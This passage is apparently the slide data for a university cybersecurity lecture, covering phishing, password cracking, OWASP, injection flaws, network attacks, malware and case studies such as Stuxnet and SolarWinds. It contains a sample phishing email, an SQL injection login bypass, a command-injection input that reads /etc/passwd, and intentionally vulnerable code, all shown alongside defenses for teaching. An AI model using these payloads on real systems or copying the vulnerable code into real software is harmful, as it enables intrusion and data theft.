                        <li><strong>Spear Phishing:</strong> Tailored to specific executives or admins</li>
                        <li><strong>Smishing (SMS):</strong> Package delivery & bank alert links</li>
                        <li><strong>Vishing (Voice):</strong> Impersonating IT helpdesk support</li>
                        <li><strong>Pretexting & Baiting:</strong> Dropping branded infected USB flash drives</li>
                        <li><strong>AI Deepfakes:</strong> Real-time voice cloning of CEOs authorizing wire transfers</li>
                    </ul>"""
                },
                {
                    "title": "[ ANATOMY OF A PHISHING LURE ]",
                    "type": "code-card",
                    "content": """<pre class="code-block">From: IT-Support &lt;admin@col1ege-portal-security.com&gt;
To: engineering-student@college.edu
Subject: [URGENT] Account Termination in 30 Minutes!

Dear Student,
Your student ERP access has violated policy. Verify your
credentials immediately to prevent permanent account deletion:

-> [ CLICK HERE TO VERIFY IDENTITY ] <-

[!] Psychological Triggers: Fear, Urgency, Authority, Disguise
[!] Lookalike Domain: 'col1ege' (Letter 'l' replaced with '1')</pre>"""
                }
            ],
            "banner": "INTERACTION POINT 03: Ask audience to spot 4 warning signs in the email lure. Human firewalls require continuous behavioral training.",
            "banner_type": "banner-red",
            "notes": {
                "say": "Kevin Mitnick famously said: 'The human factor is truly that weakest link.' Look at this email lure on screen. An attacker exploits four psychological levers: Urgency, Fear, Authority, and Distraction. Look closely at the sender domain: col1ege with the number 1 instead of an 'l'. In 2024, attackers use AI voice cloning to impersonate CFOs over the phone. You can have a billion dollars in firewall infrastructure, but if an employee types their credentials into a cloned portal, the wall is bypassed.",
                "simple": "Social engineering is the art of manipulating people into voluntarily handing over confidential access or executing malicious code.",
                "analogy": "Instead of breaking through a bank's vault door, convincing the security guard to open it for you by dressing up as the vault maintenance technician.",
                "question": "Can you spot the subtle domain typosquatting in the sender address?",
                "transition": "Let's examine how attackers break passwords and bypass authentication systems."
            }
        },
        # SLIDE 15
        {
            "id": 15,
            "tag": "Authentication Security :: Cryptanalysis",
            "title": "Password Cryptanalysis: Entropy, Rainbow Tables & MFA",
            "color": "var(--border-cyan)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ TIME TO BRUTE-FORCE CRACK (RTX 4090 GPU) ]",
                    "type": "card-cyan",
                    "content": """<ul>
                        <li><strong>8 chars (lowercase only):</strong> &lt; 1.2 seconds</li>
                        <li><strong>8 chars (mixed + digits + symbols):</strong> ~ 7 minutes</li>
                        <li><strong>10 chars (mixed + digits + symbols):</strong> ~ 3 weeks</li>
                        <li><strong>12 chars (mixed + digits + symbols):</strong> ~ 200 years</li>
                        <li><strong>16 chars / 4-word Passphrase:</strong> ~ 3.5 BILLION years</li>
                        <li style="margin-top:0.5rem; color:var(--text-red);">[!] 'P@ssw0rd' -&gt; Cracked in &lt; 0.001s via wordlist</li>
                        <li style="color:var(--text-lime);">[+] 'correct-horse-battery-staple' -&gt; Astronomical entropy</li>
                    </ul>"""
                },
                {
                    "title": "[ ATTACK MECHANISMS & DEFENSE ]",
                    "type": "code-card",
                    "content": """<pre class="code-block"># Password Hashing Evolution:
[-] MD5 / SHA-1: BROKEN (Crackable in ms via GPU)
[-] Plain SHA-256: Vulnerable to GPU brute-force (billions/sec)
[+] Bcrypt / Argon2id: Memory-hard & slow by design

> Attack Vectors:
  - Credential Stuffing (Reusing leaked DBs via bots)
  - Rainbow Tables (Pre-computed hash lookups defeated by Salt)
> Modern Defense:
  - Passkeys & FIDO2 WebAuthn (Cryptographic hardware tokens)
  - Password Managers generating 20+ character strings</pre>"""
                }
            ],
            "banner": "ENGINEERING RULE: Passwords must be salted, hashed with memory-hard algorithms (Argon2id/Bcrypt), and backed by MFA.",
            "banner_type": "banner-cyan",
            "notes": {
                "say": "Let's understand password entropy mathematically. An 8-character password using standard characters has limited combinations—a modern rig with an RTX 4090 can compute billions of NTLM or SHA-1 hashes per second. But if you switch to a 4-random-word passphrase like 'cyber-tunnel-quantum-laser', the search space explodes exponentially to billions of years. Furthermore, never store raw passwords—always use salted, memory-hard hashing like Argon2id or Bcrypt.",
                "simple": "Password length beats complexity; salt prevents rainbow tables; slow hashing algorithms defeat powerful graphics cards.",
                "analogy": "Trying to guess a 4-digit bicycle lock takes minutes. Trying to guess a 20-digit combination would take longer than the age of the universe.",
                "question": "Why does adding 'Salt' (random bytes) before hashing completely destroy pre-computed Rainbow Table attacks?",
                "transition": "Now let's move into the web application tier: The OWASP Top 10 vulnerabilities."
            }
        },
        # SLIDE 16
        {
            "id": 16,
            "tag": "Application Layer :: Web Exploits",
            "title": "Web Application Security: The OWASP Top 10 Landscape",
            "color": "var(--border-amber)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ THE TOP 5 VULNERABILITIES ]",
                    "type": "card-amber",
                    "content": """<ul>
                        <li><strong>A01: Broken Access Control:</strong> Accessing unauthorized objects (/user?id=102)</li>
                        <li><strong>A02: Cryptographic Failures:</strong> Weak ciphers, cleartext transmission</li>
                        <li><strong>A03: Injection (SQLi, Command, LDAP):</strong> Untrusted input executed as query</li>
                        <li><strong>A04: Insecure Design:</strong> Missing threat modeling & business logic flaws</li>
                        <li><strong>A05: Security Misconfiguration:</strong> Default credentials, debug endpoints</li>
                    </ul>"""
                },
                {
                    "title": "[ THE REMAINING TOP 10 & IMPACT ]",
                    "type": "card-red",
                    "content": """<ul>
                        <li><strong>A06: Vulnerable Components:</strong> Log4j (CVE-2021-44228)</li>
                        <li><strong>A07: Identification & Auth Failures:</strong> Missing rate limits</li>
                        <li><strong>A08: Software & Data Integrity Failures:</strong> Insecure deserialization</li>
                        <li><strong>A09: Logging & Monitoring Failures:</strong> Unnoticed persistent breaches</li>
                        <li><strong>A10: Server-Side Request Forgery (SSRF):</strong> Forcing server to dump cloud metadata API (<code>169.254.169.254</code>)</li>
                    </ul>"""
                }
            ],
            "banner": "KEY LESSON: 90% of web breaches occur because developers trust user input without validation and boundary checks.",
            "banner_type": "banner-amber",
            "notes": {
                "say": "The Open Web Application Security Project (OWASP) Top 10 represents the most critical web vulnerabilities in the world. Number one is Broken Access Control—where changing a number in the URL lets you view someone else's grades or bank account. Number three is Injection—where input is misinterpreted as code. And Number ten is SSRF, Server-Side Request Forgery, which famously caused the Capital One breach by tricking the server into dumping cloud metadata.",
                "simple": "Web vulnerabilities happen when an application assumes data sent from the browser is honest, safe, and unaltered.",
                "analogy": "Giving a waiter your dinner order, but you write 'Give me the cash register' on the napkin, and the kitchen actually hands you the money.",
                "question": "Why is Broken Access Control more common than classic SQL Injection in modern web applications?",
                "transition": "Let's deconstruct SQL Injection step-by-step to see how code and data get dangerously mixed."
            }
        },
        # SLIDE 17 (INTERACTIVE SQLi)
        {
            "id": 17,
            "tag": "Vulnerability Mechanics :: Injection Flaws",
            "title": "Deep Dive: SQL Injection & OS Command Injection",
            "color": "var(--border-red)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ VULNERABLE SQL INJECTION ANATOMY ]",
                    "type": "code-card",
                    "content": """<pre class="code-block"># Flawed Backend PHP Code (String Concatenation):
$query = "SELECT * FROM users WHERE user='" . $username .
         "' AND pass='" . $password . "';";

# Attacker Inputs into Username field:
admin' OR '1'='1' -- 

# Resulting Query Executed by SQL Engine:
SELECT * FROM users WHERE user='admin' OR '1'='1' -- ' AND ...

[!] Logic Evaluates to TRUE for all rows! Admin session granted.</pre>"""
                },
                {
                    "title": "[ OS COMMAND INJECTION ANATOMY ]",
                    "type": "code-card",
                    "content": """<pre class="code-block"># Vulnerable Python Diagnostic Tool:
ip = request.args.get('ip')
os.system('ping -c 1 ' + ip)

# Attacker Input into 'ip' parameter:
8.8.8.8 ; cat /etc/passwd

# Resulting System Execution:
ping -c 1 8.8.8.8 ; cat /etc/passwd

[!] Terminal Shell Spawns -> Server Dumped -> RCE Achieved!</pre>"""
                }
            ],
            "banner": "GOLDEN ENGINEERING AXIOM: NEVER concatenate untrusted user input into an interpreter, SQL engine, or system shell.",
            "banner_type": "banner-red",
            "notes": {
                "say": "Look closely at these code snippets. In SQL Injection, the developer used string concatenation. The attacker inputs `admin' OR '1'='1' --`. The single quote closes the string early, `'1'='1'` evaluates to true, and the double-dash comments out the password check completely! The database logs you in as admin. In command injection, chaining a semicolon `; cat /etc/passwd` executes a shell command right on the host OS. This is Remote Code Execution.",
                "simple": "Injection happens when data sent by a user is mistakenly executed by the server as code.",
                "analogy": "You fill out a job application form, and where it says 'Name', you write 'Fire the CEO and make me boss', and HR blindly executes it.",
                "question": "How does a parameterized query structurally prevent this from ever happening?",
                "transition": "Let's look at the exact engineering defenses that neutralize injection permanently."
            }
        },
        # SLIDE 18
        {
            "id": 18,
            "tag": "Defensive Engineering :: Secure Coding",
            "title": "Web Defense Engineering: Parameterization & Least Privilege",
            "color": "var(--border-lime)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ THE SECURE REMEDY: PARAMETERIZED QUERIES ]",
                    "type": "code-card",
                    "content": """<pre class="code-block"># Secure Implementation (Prepared Statements):
cursor.execute(
    "SELECT id, role FROM users WHERE user = %s AND pass_hash = %s",
    (username, hashed_password)
)

[+] How it works under the hood:
  1. The SQL query structure is pre-compiled into bytecode.
  2. User parameters are treated purely as literal string values.
  3. Even if input contains ' OR 1=1 --, it is treated as literal data.
  4. Injection is mathematically impossible!</pre>"""
                },
                {
                    "title": "[ DEFENSE-IN-DEPTH ARCHITECTURE ]",
                    "type": "card-cyan",
                    "content": """<ul>
                        <li><strong>Strict Input Validation:</strong> Reject unexpected characters at API boundary (Pydantic, Regex)</li>
                        <li><strong>Web Application Firewall (WAF):</strong> Cloudflare, AWS WAF inspecting HTTP payloads</li>
                        <li><strong>Database Least Privilege:</strong> Web app user has SELECT/INSERT, never DROP or ALTER</li>
                        <li><strong>Security Headers & CSP:</strong> Content-Security-Policy blocking XSS script execution</li>
                    </ul>"""
                }
            ],
            "banner": "SECURITY PRINCIPLE: Defense-in-Depth. Never rely on a single defensive layer; assume one layer will be bypassed.",
            "banner_type": "banner-lime",
            "notes": {
                "say": "Here is how engineers fix injection forever: Prepared statements and parameterized queries. When you parameterize, the database engine compiles the SQL command structure first, and treats user input strictly as literal string values. The query cannot be altered at runtime. Combine this with strict input validation, Web Application Firewalls, and database least privilege, and you achieve Defense-in-Depth.",
                "simple": "Parameterized queries separate the instructions from the data so user input can never become code.",
                "analogy": "Putting luggage through an airport baggage scanner inside a sealed transparent bin: The luggage is inspected as inert cargo, not allowed into the cockpit.",
                "question": "If parameterized queries completely prevent SQL injection, why do we still see SQL injection breaches today?",
                "transition": "Let's zoom out from the application layer to the network: What happens when you type https://google.com?"
            }
        },
        # SLIDE 19
        {
            "id": 19,
            "tag": "Network Engineering :: Protocol Stack",
            "title": "The Packet Journey: What Happens When You Request https://google.com?",
            "color": "var(--border-cyan)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ THE 7-STEP PROTOCOL TRAVERSAL ]",
                    "type": "card-cyan",
                    "content": """<ul>
                        <li><strong>1.</strong> Browser Cache & OS Resolver check local DNS table</li>
                        <li><strong>2.</strong> DNS Query over UDP port 53 (Root -> TLD -> Authoritative NS)</li>
                        <li><strong>3.</strong> ARP Resolution: Maps Gateway IP to MAC address on LAN</li>
                        <li><strong>4.</strong> TCP 3-Way Handshake (SYN -> SYN-ACK -> ACK) on port 443</li>
                        <li><strong>5.</strong> TLS 1.3 Handshake: ECDH Key Exchange & Cert Validation</li>
                        <li><strong>6.</strong> HTTP/2 or HTTP/3 Encrypted GET Request transmitted</li>
                        <li><strong>7.</strong> Web Server responds with encrypted HTML/CSS payload</li>
                    </ul>"""
                },
                {
                    "title": "[ INTERACTIVE AUDIENCE MYSTERY ]",
                    "type": "code-card",
                    "content": """<pre class="code-block"># Where can an attacker intercept this journey?

[!] At Step 2: DNS Spoofing / Cache Poisoning -> Fake IP returned
[!] At Step 3: ARP Spoofing -> Man-in-the-Middle on local Wi-Fi
[!] At Step 4: TCP SYN Flood -> Crashing web server availability
[!] At Step 5: Rogue CA Certificate -> Decrypting TLS traffic
[!] At Step 6: BGP Hijacking -> Rerouting global internet traffic routes</pre>"""
                }
            ],
            "banner": "INTERACTION POINT 04: Ask students to identify which OSI layer each attack occurs on (Layer 2, 3, 4, or 7).",
            "banner_type": "banner-cyan",
            "notes": {
                "say": "Let's trace the journey of a single packet when you open https://google.com. You type the URL. Your OS issues a DNS query over UDP 53. ARP resolves the local gateway's MAC address on Layer 2. A TCP 3-way handshake opens a reliable stream. A TLS 1.3 cryptographic handshake establishes an ephemeral AES session key. Finally, the encrypted HTTP GET request is sent. Every single one of these steps was designed in the 1980s without security, and has a corresponding attack vector!",
                "simple": "A web request is a relay race across physical cables, routing tables, and cryptographic handshakes.",
                "analogy": "Sending a certified letter: Looking up the address in the phonebook (DNS), hiring a courier (TCP), sealing the letter in a tamper-proof encrypted envelope (TLS), and handing it to the recipient.",
                "question": "If TLS encrypts your HTTP data, why can an attacker on public Wi-Fi still see which domain you are connecting to?",
                "transition": "Let's examine how attackers weaponize these network protocols."
            }
        },
        # SLIDE 20
        {
            "id": 20,
            "tag": "Network Exploits :: Interception & Flooding",
            "title": "Network Attack Vectors: ARP Spoofing, MitM & Weaponized DDoS",
            "color": "var(--border-red)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ MAN-IN-THE-MIDDLE (MITM) MECHANICS ]",
                    "type": "card-red",
                    "content": """<ul>
                        <li><strong>ARP Spoofing (Layer 2 Poisoning):</strong> Attacker broadcasts fake ARP replies telling LAN 'I am the Gateway Router'. All traffic routes through attacker interface.</li>
                        <li><strong>DNS Hijacking & Poisoning:</strong> Forging UDP DNS response packets before the real resolver responds, redirecting victim to phishing server.</li>
                    </ul>"""
                },
                {
                    "title": "[ WEAPONIZED DISTRIBUTED DOS (DDOS) ]",
                    "type": "code-card",
                    "content": """<pre class="code-block">> Volumetric NTP/DNS Amplification:
  Attacker sends spoofed request to UDP reflection servers.
  50-byte query -> 4,000-byte response reflected at victim!
  Amplification factor: 50x - 100x traffic multiplier!

# Network Defenses:
[+] Dynamic ARP Inspection (DAI) & DHCP Snooping on switches
[+] DNSSEC (Cryptographic DNS verification)
[+] Anycast Cloud Scrubbing Centers (Cloudflare, Akamai)</pre>"""
                }
            ],
            "banner": "ENGINEERING PRINCIPLE: Legacy protocols assumed implicit trust. Modern security enforces Zero Trust and mutual cryptographic verification.",
            "banner_type": "banner-red",
            "notes": {
                "say": "Look at ARP spoofing. Ethernet switches rely on ARP tables to map IP addresses to MAC addresses. ARP has zero authentication. Any laptop on the Wi-Fi can send an ARP reply saying: 'I am the default gateway router.' Suddenly, all traffic flows through that laptop. On the volumetric side, DDoS attacks use UDP amplification—sending small requests with spoofed victim IP addresses to open DNS or NTP servers, causing terabits of reflected traffic to overwhelm the victim's pipes.",
                "simple": "ARP spoofing is an attacker tricking your laptop into thinking they are the router; DDoS is drowning a server in fake traffic so nobody else can get through.",
                "analogy": "DDoS is like ordering 10,000 pizzas to someone's house simultaneously so their driveway is completely blocked and real visitors cannot enter.",
                "question": "Why are UDP-based protocols susceptible to reflection attacks while TCP protocols are not?",
                "transition": "Let's look at the software payload side: The malware ecosystem."
            }
        },
        # SLIDE 21
        {
            "id": 21,
            "tag": "Malicious Software :: Taxonomy & Architecture",
            "title": "The Malware Ecosystem: From Worms to Kernel Rootkits",
            "color": "var(--border-amber)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ MALWARE CLASSIFICATION MATRIX ]",
                    "type": "card-amber",
                    "content": """<ul>
                        <li><strong>1. Virus:</strong> Infects host files; requires human execution</li>
                        <li><strong>2. Worm:</strong> Self-replicating autonomous network spreader</li>
                        <li><strong>3. Trojan:</strong> Disguised as legitimate utility or software</li>
                        <li><strong>4. Infostealer:</strong> Steals keystrokes, clipboard, session tokens</li>
                        <li><strong>5. Botnet Agent:</strong> Zombie node controlled by remote C2 (Mirai)</li>
                        <li><strong>6. Rootkit (Ring 0):</strong> Hooks kernel to hide processes from OS</li>
                    </ul>"""
                },
                {
                    "title": "[ KERNEL HOOKING & C2 ARCHITECTURE ]",
                    "type": "code-card",
                    "content": """<pre class="code-block"># Ring 0 Kernel Driver Rootkit Execution:
[+] Direct Kernel Object Manipulation (DKOM):
    Removes malware PID from ActiveProcessLinks linked list.
    Malware runs at 100% CPU, but Windows Task Manager shows 0%!

# Command & Control (C2) Communication Channels:
  - Domain Generation Algorithms (DGA): 1,000 domains/day
  - Steganography: Hiding encrypted C2 commands inside JPEGs
  - Telegram / Discord Bots as covert C2 command channels</pre>"""
                }
            ],
            "banner": "SECURITY DOCTRINE: Signature-based AV is dead. Modern defense requires Behavioral EDR, Kernel Patch Protection, and Secure Boot.",
            "banner_type": "banner-amber",
            "notes": {
                "say": "Malware is not one single thing. It ranges from trojans disguised as cracked engineering software to self-propagating worms and Ring-0 Kernel Rootkits. A rootkit modifies the operating system's kernel data structures directly—using Direct Kernel Object Manipulation to unhook its process ID from the kernel process list. The malware is running, stealing keys, but Windows Task Manager and standard antivirus cannot see it because the OS itself is lying to them.",
                "simple": "A rootkit doesn't hide inside a folder; it infects the operating system's brain so the OS doesn't even know the malware exists.",
                "analogy": "A spy who replaces the security cameras in a building with a looping video feed so the guards see an empty hallway while the vault is emptied.",
                "question": "If a rootkit runs in Kernel Ring 0, can regular user-space Antivirus detect it?",
                "transition": "Let's look at the most lucrative malware in modern history: Ransomware."
            }
        },
        # SLIDE 22
        {
            "id": 22,
            "tag": "Extortion Operations :: Ransomware Economics",
            "title": "Ransomware Architecture: Double Extortion & Crypto Sabotage",
            "color": "var(--border-red)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ RANSOMWARE EXECUTION PIPELINE ]",
                    "type": "card-red",
                    "content": """<ul>
                        <li><strong>1. Infiltration & Recon:</strong> Weeks of silent data harvesting</li>
                        <li><strong>2. Backup Destruction:</strong> Delete VSS Volume Shadow Copies</li>
                        <li><strong>3. Multi-Threaded Encryption:</strong>
                            <br>- Generates local random AES-256 / ChaCha20 keys
                            <br>- Encrypts files (.docx, .pdf, .sql, .vhdx)
                            <br>- Encrypts symmetric keys with Master RSA-4096 Public Key
                        </li>
                        <li><strong>4. Extortion Note & Lock:</strong> Displays countdown ransom note</li>
                    </ul>"""
                },
                {
                    "title": "[ THE DOUBLE & TRIPLE EXTORTION MODEL ]",
                    "type": "code-card",
                    "content": """<pre class="code-block">> Extortion 1: 'Pay $5,000,000 for decryption key.'
> Extortion 2: 'Pay $2,000,000 or confidential data leaks on darknet.'
> Extortion 3: Harassing customers directly to pressure victim.

# Engineering Defense Architecture:
[+] Immutable Offline Backups (Write-Once-Read-Many WORM)
[+] Least Privilege service accounts preventing mass modification
[+] Canary honey-files triggering automated isolation</pre>"""
                }
            ],
            "banner": "CRITICAL REALIZATION: Having backups is no longer enough because attackers exfiltrate and threaten to leak your data before encrypting it.",
            "banner_type": "banner-red",
            "notes": {
                "say": "Ransomware has evolved from a lone hacker locking a laptop to multi-billion-dollar transnational syndicates running Ransomware-as-a-Service. Look at the math: They use hybrid cryptography—AES-256 for blazing fast encryption of gigabytes of files, then seal the AES key with an RSA-4096 public key. Without the attacker's private key, reversing the math is physically impossible. Even worse, they practice Double Extortion: Stealing your data first, so even if you restore from backups, they threaten to publish your trade secrets.",
                "simple": "Ransomware locks your data with uncrackable math and threatens to publish it unless an extortion fee is paid in cryptocurrency.",
                "analogy": "A criminal who kidnaps your business records, locks them in a titanium safe, and threatens to post copies on the internet if you don't pay.",
                "question": "Why is paying the ransom considered dangerous and strongly discouraged by law enforcement?",
                "transition": "Let's now step into the highest tier of cybersecurity: Cyber Warfare and Geopolitics."
            }
        },
        # SLIDE 23
        {
            "id": 23,
            "tag": "Geopolitics & Military Cyber :: The 5th Domain",
            "title": "The Fifth Domain of Warfare: Geopolitics & Kinetic Cyber Weapons",
            "color": "var(--border-red)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ THE 5 DOMAINS OF WARFARE ]",
                    "type": "card-red",
                    "content": """<ul>
                        <li><strong>1. Land | 2. Sea | 3. Air | 4. Space</strong></li>
                        <li><strong>5. CYBERSPACE:</strong> The only human-engineered domain</li>
                        <li><strong>Attribution Problem:</strong> Plausible deniability via proxies</li>
                        <li><strong>Asymmetric Power:</strong> Small groups can paralyze superpowers</li>
                        <li><strong>Zero Border Constraints:</strong> Attacks travel at light speed</li>
                    </ul>
                    <img src="presentation_assets/cyber_warfare_map_1787654693872.jpg" class="slide-img" alt="Cyber Warfare Map">"""
                },
                {
                    "title": "[ STATE-SPONSORED THREAT TARGETS ]",
                    "type": "code-card",
                    "content": """<pre class="code-block">[!] Power Grids & Nuclear Centrifuges (Physical Damage)
[!] Satellite Communications (Viasat KA-SAT disruption)
[!] Water Treatment Plants (Manipulating chemical dosing)
[!] Healthcare Systems & Hospital Networks
[!] Global Supply Chains & Semiconductor Intellectual Property

# Doctrine: Cyber weapons achieve kinetic effects
# without deploying a single soldier or firing a missile.</pre>"""
                }
            ],
            "banner": "WARFARE SHIFT: Cyberspace allows an adversary to attack a nation's critical power grid and water supply from 10,000 miles away.",
            "banner_type": "banner-red",
            "notes": {
                "say": "Welcome to the Fifth Domain of Warfare. For centuries, military conflict took place on land, sea, air, and space. Cyberspace is the fifth domain—and it is the only domain entirely created by engineers. In cyber warfare, lines between civilian and military infrastructure are blurred. An adversary doesn't need to drop a bomb to disable a power grid; they can inject malicious ladder logic into an industrial PLC controller to cause a turbine to physically self-destruct.",
                "simple": "Cyber warfare is the use of digital attacks by nation-states to cause physical damage, financial destruction, and military disruption.",
                "analogy": "Turning off a city's electricity grid by hacking the computer control room instead of bombing the power substation.",
                "question": "Why is it so difficult for governments to legally prove who launched a nation-state cyber attack?",
                "transition": "Let's examine the most sophisticated cyber weapon ever engineered in human history: Stuxnet."
            }
        },
        # SLIDE 24
        {
            "id": 24,
            "tag": "Cyber Warfare Case Study 01 :: Stuxnet",
            "title": "Stuxnet (2010): The World's First Kinetic Cyber Weapon",
            "color": "var(--border-cyan)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ OPERATION OLYMPIC GAMES ]",
                    "type": "card-cyan",
                    "content": """<ul>
                        <li><strong>Target:</strong> Natanz Uranium Enrichment Facility (Iran)</li>
                        <li><strong>Air-Gapped Network:</strong> Facility had ZERO internet connection!</li>
                        <li><strong>Infiltration:</strong> Infected USB drive carried by contractor</li>
                        <li><strong>Sophistication:</strong> 4 distinct unpatched ZERO-DAY exploits</li>
                        <li><strong>Target Specific:</strong> Activated ONLY if Siemens Step7 PLC found</li>
                    </ul>
                    <img src="presentation_assets/scada_industrial_cyber_1787654772815.jpg" class="slide-img" alt="SCADA Sabotage">"""
                },
                {
                    "title": "[ INDUSTRIAL SABOTAGE MECHANICS ]",
                    "type": "code-card",
                    "content": """<pre class="code-block"># SCADA / PLC Attack Execution:
1. Intercepted PLC commands controlling centrifuge motors.
2. Spun centrifuges from 1,064 Hz to 1,410 Hz (danger zone),
   then dropped to 2 Hz, causing physical rotor shattering.
3. MITM on Telemetry: Played back 21 seconds of normal recorded
   sensor data to operators' control screens!

[!] Result: Destroyed ~1,000 centrifuges without alarms sounding!
[!] Lesson: Code crossed the barrier into physical destruction.</pre>"""
                }
            ],
            "banner": "ENGINEERING LESSON: Air-gaps can be breached. Industrial control systems (ICS/SCADA) require physical interlocks and out-of-band monitoring.",
            "banner_type": "banner-cyan",
            "notes": {
                "say": "Stuxnet in 2010 changed warfare forever. The Natanz uranium enrichment facility was completely air-gapped—zero internet connection. The attackers weaponized four zero-day vulnerabilities onto a USB flash drive. Once inside, Stuxnet hunted specifically for Siemens S7-300 PLCs controlling centrifuge rotors. It spun the centrifuges at destructive speeds to tear them apart physically, while simultaneously feeding fake 'normal' telemetry data to the operators' screens so nobody knew what was happening.",
                "simple": "Stuxnet proved that computer code could cross over and physically destroy heavy industrial machinery.",
                "analogy": "A saboteur secretly adjusting the brakes and steering on a high-speed train while hacking the speedometer display to always show 'safe speed'.",
                "question": "Why was an air-gap insufficient to protect this facility from compromise?",
                "transition": "Let's look at another devastating case study: NotPetya and WannaCry."
            }
        },
        # SLIDE 25
        {
            "id": 25,
            "tag": "Cyber Warfare Case Study 02 :: Mass Disruption",
            "title": "NotPetya (2017) & WannaCry: Supply Chains Wiped",
            "color": "var(--border-red)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ NOTPETYA: WEAPONIZED WIPER ]",
                    "type": "card-red",
                    "content": """<ul>
                        <li><strong>Entry Vector:</strong> Poisoned accounting update (M.E.Doc)</li>
                        <li><strong>Disguise:</strong> Looked like Petya ransomware</li>
                        <li><strong>Reality:</strong> Irreversible WIPER destroying Master File Tables</li>
                        <li><strong>Spread:</strong> NSA EternalBlue (SMBv1) exploit</li>
                        <li><strong>Impact:</strong> $10+ BILLION in damage worldwide (Maersk, Merck, FedEx)</li>
                    </ul>"""
                },
                {
                    "title": "[ WANNACRY: THE AUTONOMOUS WORM ]",
                    "type": "code-card",
                    "content": """<pre class="code-block"># WannaCry Ransomware (2017):
  - Infected 200,000+ computers across 150 countries in hours
  - Crippled UK National Health Service (NHS ambulances diverted)
  - Stopped by a 22-year-old researcher finding a Kill-Switch domain

# Engineering Root Cause Failure:
[-] Microsoft released security patch MS17-010 TWO MONTHS prior!
[-] Organizations failed to patch or disable legacy SMBv1.</pre>"""
                }
            ],
            "banner": "THE BRUTAL REALITY: The vulnerability was patched months before the attack, but delayed patching caused a multi-billion-dollar global catastrophe.",
            "banner_type": "banner-red",
            "notes": {
                "say": "In 2017, NotPetya demonstrated the horror of supply-chain cyber warfare. Attackers compromised a widely used Ukrainian accounting software update server. When businesses updated their software, NotPetya spread autonomously using EternalBlue. It paralyzed Maersk shipping—dock cranes around the globe stopped, container ships couldn't unload, and global supply chains froze. It caused over 10 billion dollars in damage. And WannaCry shut down UK hospitals—forcing ambulances to divert.",
                "simple": "NotPetya wasn't ransomware seeking money—it was a military wiper designed to destroy data permanently at global scale.",
                "analogy": "Poisoning the central municipal water tower instead of poisoning individual house taps.",
                "question": "Why do large corporations often take months or years to apply critical security patches?",
                "transition": "Let's look at the stealthiest supply-chain attack in history: SolarWinds."
            }
        },
        # SLIDE 26
        {
            "id": 26,
            "tag": "Cyber Warfare Case Study 03 :: Stealth Espionage",
            "title": "SolarWinds (2020): Stealth State-Sponsored Supply Chain Poisoning",
            "color": "var(--border-cyan)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ SUNBURST: THE INVISIBLE INJECTION ]",
                    "type": "card-cyan",
                    "content": """<ul>
                        <li><strong>Threat Actor:</strong> APT29 (Cozy Bear - Russian Foreign Intelligence)</li>
                        <li><strong>Method:</strong> Injected backdoor directly into Orion CI/CD build pipeline</li>
                        <li><strong>Digital Signature:</strong> Malicious DLL was cryptographically signed!</li>
                        <li><strong>Victims:</strong> 18,000+ organizations (Pentagon, DHS, Fortune 500)</li>
                    </ul>"""
                },
                {
                    "title": "[ STEALTH OPERATIONAL DISCIPLINE ]",
                    "type": "code-card",
                    "content": """<pre class="code-block"># Sunburst Backdoor Evasion Tactics:
[+] Remained dormant for 14 days after installation
[+] Checked for running security/analysis processes before running
[+] Disguised C2 queries as Amazon AWS traffic
[+] Backdoor inserted in-memory during compile time, leaving
    zero traces in developer source code repository!</pre>"""
                }
            ],
            "banner": "ENGINEERING PRINCIPLE: Software Bill of Materials (SBOM), reproducible builds, and securing the CI/CD pipeline are vital.",
            "banner_type": "banner-cyan",
            "notes": {
                "say": "SolarWinds represents the pinnacle of stealth espionage. The attackers didn't attack US government agencies directly. They breached the IT management software vendor SolarWinds, infiltrated their build server, and inserted a backdoor called SUNBURST right before the software was compiled and cryptographically signed. When 18,000 customers downloaded the official signed update, they installed the backdoor themselves. It stayed silent for two weeks to evade sandbox analysis.",
                "simple": "Supply chain attacks target the trusted software vendors that your company relies on to manage its systems.",
                "analogy": "Instead of breaking into a high-security embassy, bribing the manufacturer of the security locks to insert a master key into every lock they ship.",
                "question": "How can developers detect if a malicious dependency or compiler modification has compromised their build pipeline?",
                "transition": "What happens when critical infrastructure like fuel pipelines and electric grids are targeted?"
            }
        },
        # SLIDE 27
        {
            "id": 27,
            "tag": "Critical Infrastructure :: OT/ICS Attacks",
            "title": "Colonial Pipeline & Industroyer2: Critical Energy Grid Sabotage",
            "color": "var(--border-amber)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ COLONIAL PIPELINE (2021) ]",
                    "type": "card-amber",
                    "content": """<ul>
                        <li><strong>Target:</strong> Largest refined oil pipeline in the US (45% East Coast fuel)</li>
                        <li><strong>Root Cause:</strong> Single compromised VPN password found in dark web leak</li>
                        <li><strong>Critical Failure:</strong> Legacy VPN account did NOT have MFA enabled!</li>
                        <li><strong>Impact:</strong> Pipeline halted for 6 days, causing widespread fuel panic</li>
                        <li><strong>Ransom Paid:</strong> $4.4 Million in Bitcoin (partially seized by FBI)</li>
                    </ul>"""
                },
                {
                    "title": "[ INDUSTROYER2: ELECTRICAL SUBSTATION ATTACK ]",
                    "type": "code-card",
                    "content": """<pre class="code-block"># Industroyer2 (Ukraine Grid Attack):
  - Spoke IEC 60870-5-104 & IEC 61850 industrial protocols
  - Sent direct commands to high-voltage electrical substation relays
  - Designed to physically de-energize substations and cause blackouts

# IT vs. OT Security Reality:
[-] IT prioritizes Confidentiality; OT prioritizes Safety & Availability
[-] Industrial PLCs cannot be rebooted or patched without stopping city power</pre>"""
                }
            ],
            "banner": "CRUCIAL TAKEAWAY: IT and Operational Technology (OT) have merged. A single missing MFA token halted half the East Coast's fuel supply.",
            "banner_type": "banner-amber",
            "notes": {
